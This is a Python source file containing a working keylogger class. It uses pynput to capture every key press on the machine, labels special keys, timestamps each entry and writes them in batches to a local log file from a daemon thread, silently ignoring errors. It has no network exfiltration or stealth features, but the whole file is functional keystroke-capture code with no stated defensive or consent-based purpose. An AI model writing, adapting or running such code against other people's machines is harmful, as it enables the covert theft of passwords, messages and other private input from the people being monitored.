import os
import time
import threading
from datetime import datetime
from pathlib import Path

try:
    from pynput import keyboard
except Exception:
    keyboard = None

class Keylogger:
    def __init__(self, log_path: Path):
        self.log_path = log_path
        self.log_path.parent.mkdir(parents=True, exist_ok=True)
        self._listener = None
        self._lock = threading.Lock()
        self._buf = []

    def _fmt(self, key) -> str:
        try:
            return key.char
        except AttributeError:
            pass
        special = {
            "space":     " ",
            "enter":     "\n",
            "tab":       "\t",
            "backspace": "[BKSP]",
            "esc":       "[ESC]",
            "shift":     "[SHIFT]",
            "shift_r":   "[SHIFT]",
            "ctrl_l":    "[CTRL]",
            "ctrl_r":    "[CTRL]",
            "alt_l":     "[ALT]",
            "alt_r":     "[ALT]",
            "caps_lock": "[CAPS]",
            "delete":    "[DEL]",
            "cmd":       "[WIN]",
            "cmd_r":     "[WIN]",
        }
        name = str(key).replace("Key.", "")
        return special.get(name, f"[{name.upper()}]")

    def _on_press(self, key):
        ts = datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
        entry = f"[{ts}] {self._fmt(key)}"
        with self._lock:
            self._buf.append(entry)
            if len(self._buf) >= 20:
                self._flush_locked()

    def _flush_locked(self):
        try:
            with open(self.log_path, "a", encoding="utf-8") as f:
                for e in self._buf:
                    f.write(e + "\n")
            self._buf.clear()
        except Exception:
            pass

    def flush(self):
        with self._lock:
            self._flush_locked()

    def start(self):
        if keyboard is None:
            return
        if self._listener and self._listener.is_alive():
            return
        self._listener = keyboard.Listener(on_press=self._on_press)
        self._listener.daemon = True
        self._listener.start()

    def stop(self):
        if self._listener:
            self._listener.stop()
            self._listener = None
        self.flush()
